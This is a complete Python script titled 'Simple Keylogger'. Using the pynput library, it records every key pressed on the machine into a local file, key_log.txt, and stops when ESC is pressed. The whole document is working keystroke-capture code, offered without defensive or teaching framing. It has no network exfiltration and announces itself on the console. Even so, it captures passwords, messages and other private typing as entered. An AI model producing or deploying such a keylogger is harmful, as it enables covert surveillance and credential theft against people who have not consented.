from pynput import keyboard


log_file = "key_log.txt"


def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(key.char)
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f" [{key}] ")


def on_release(key):
    # Stop listener when ESC is pressed
    if key == keyboard.Key.esc:
        print("\nKeylogger stopped.")
        return False


def main():
    print("=== Simple Keylogger ===")
    print("Logging started...")
    print("Press ESC to stop logging.\n")

    with keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    ) as listener:
        listener.join()


if __name__ == "__main__":
    main()
